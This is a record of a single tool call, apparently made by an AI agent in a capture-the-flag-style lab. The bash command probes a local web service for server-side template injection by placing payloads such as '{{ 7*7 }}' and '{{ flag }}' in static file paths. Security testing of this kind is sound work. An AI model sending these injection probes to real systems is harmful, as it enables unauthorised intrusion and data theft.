# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"J=/tmp/pp_3.txt; B=http://127.0.0.1:32823\nenc(){ python3 -c \"import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1],safe=''))\" \"$1\"; }\ntest_p(){ E=$(enc \"$1\"); code=$(curl -s -b $J --path-as-is -o /tmp/pv.out -w '%{http_code}' \"$B$2$E\"); echo \"== $1 -\u003e $code\"; grep -oE '\u003ctitle\u003e[^\u003c]*' /tmp/pv.out | head -1; head -c 120 /tmp/pv.out | tr '\\n' ' '; echo; rm -f /tmp/pv.out; }\ntest_p '{{ DEBUG }}.js' '/static/js/'\ntest_p '{{ user.username }}.js' '/static/js/'\ntest_p '{{ request.user.username }}.js' '/static/js/'\ntest_p '{{ 7*7 }}.js' '/static/js/'\ntest_p '{{ flag }}.js' '/static/'"},"identifier":"static_path_template_vars"}
```

